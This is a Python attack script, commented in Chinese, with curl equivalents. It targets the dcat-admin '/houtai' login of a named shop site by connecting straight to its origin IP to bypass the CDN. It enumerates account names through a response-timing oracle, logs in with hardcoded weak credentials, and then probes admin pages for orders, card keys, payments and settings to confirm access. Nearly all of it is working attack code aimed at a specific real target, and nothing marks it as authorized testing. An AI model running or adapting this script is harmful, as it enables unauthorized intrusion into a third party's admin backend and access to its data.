#!/usr/bin/env python3
# dcat-admin /houtai 后台：源站直连 + 账号名时延 oracle + 弱凭据验证
# 用法: 改 HOST/ORIGIN/USER/PASS 后 python3 dcathoutai.py
import re, statistics, sys, time
import requests

HOST   = "www.faka88.shop"        # 业务域名（Host 头 + SNI）
ORIGIN = "104.223.121.13"         # 源站 IP（CAA/TXT、证书反查、DNS 历史拿到）
BASE   = f"https://{ORIGIN}"
LOGIN  = "/houtai/auth/login"
USER, PASS = "daili", "daili123456"

# 关键：trust_env=False 等价 --noproxy '*'，否则走系统代理会回到 CDN 边缘
def new_session():
    s = requests.Session()
    s.trust_env = False
    s.verify = False
    s.headers.update({"Host": HOST, "User-Agent":
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"})
    return s

def get_token(s):
    r = s.get(BASE + LOGIN, timeout=15)
    m = re.search(r'name="_token"\s+value="([^"]+)"', r.text)
    return m.group(1) if m else None

# ---------- 1) 响应时延 oracle：账号存在与否 ----------
def oracle(candidates, rounds=5):
    s = new_session()
    tok = get_token(s)                 # 复用同一 token，只换 username，避免 419 干扰
    if not tok:
        print("[!] 未取到 _token"); return
    def probe(u, p):
        t0 = time.time()
        s.post(BASE + LOGIN,
               data={"_token": tok, "username": u, "password": p, "remember": "0"},
               timeout=20, allow_redirects=False)
        return time.time() - t0
    base = [probe("zzz_nonexist_%d" % i, "x") for i in range(rounds)]
    med_base = statistics.median(base)
    print(f"[base] median={med_base:.3f}s")
    for u in candidates:
        ts = [probe(u, "wrongpass_" + str(i)) for i in range(rounds)]
        med = statistics.median(ts)
        print(f"[oracle] {u:16s} med={med:.3f}s  delta={med-med_base:+.3f}s"
              + ("  <= 账号存在" if med - med_base > 0.10 else ""))

# ---------- 2) 弱凭据验证 ----------
def login():
    s = new_session()
    tok = get_token(s)
    if not tok:
        print("[!] 未取到 _token"); return None
    r = s.post(BASE + LOGIN,
               data={"_token": tok, "username": USER, "password": PASS, "remember": "0"},
               timeout=20)
    print("[login]", r.status_code, r.text[:300])
    if r.status_code == 200 and '"status":true' in r.text.replace(" ", ""):
        return s
    return None

# ---------- 3) 会话复核 ----------
def verify(s):
    r = s.get(BASE + "/houtai", timeout=20)
    m = re.search(r"<title>(.*?)</title>", r.text, re.S)
    print(f"[verify] {r.status_code} {len(r.content)}B title={m.group(1).strip() if m else '?'}")
    for path in ("/houtai/carmis", "/houtai/import-carmis", "/houtai/goods",
                 "/houtai/daili", "/houtai/order", "/houtai/coupon",
                 "/houtai/pay", "/houtai/system-setting"):
        try:
            rr = s.get(BASE + path, timeout=20, allow_redirects=False)
            print(f"  {path:24s} -> {rr.status_code} {len(rr.content)}B")
        except Exception as e:
            print(f"  {path:24s} -> ERR {e}")

if __name__ == "__main__":
    cands = ["admin", "daili", "agent", "kefu", "boss", "test", "manager",
             "service", "guanli", "yunying", "user", "root"]
    if "--oracle" in sys.argv:
        oracle(cands)
    else:
        s = login()
        if s is not None:
            print("[+] 登录成功，会话可用"); verify(s)
        else:
            print("[-] 登录失败")

# ------------------ 手工 curl 等价流程 ------------------
# 0) 验源站
#   curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
#     --resolve www.<domain>:443:<ORIGIN_IP> https://www.<domain>/houtai/auth/login
# 1) 取 token + 会话
#   curl -sk --noproxy '*' -c jar -b jar --resolve www.<domain>:443:<ORIGIN_IP> \
#     https://www.<domain>/houtai/auth/login -o login.html
# 2) POST 登录（Laravel 一次性 _token，每次重取）
#   curl -sk --noproxy '*' -c jar -b jar --resolve www.<domain>:443:<ORIGIN_IP> \
#     -X POST https://www.<domain>/houtai/auth/login \
#     -H 'Content-Type: application/x-www-form-urlencoded' \
#     --data-urlencode '_token=<token>' -d 'username=daili&password=daili123456&remember=0'
#   期望: 200 {"status":true,"data":{"message":"登录成功 !", ... "/houtai"}}
#   422/{"status":false} = 口令错；419 = token 过期
# 3) 会话复核
#   curl -sk --noproxy '*' -b jar --resolve www.<domain>:443:<ORIGIN_IP> \
#     https://www.<domain>/houtai | head -c 400
#   期望: 200 ~30KB，<title>…后台控制中心 | 后台管理仪表盘</title>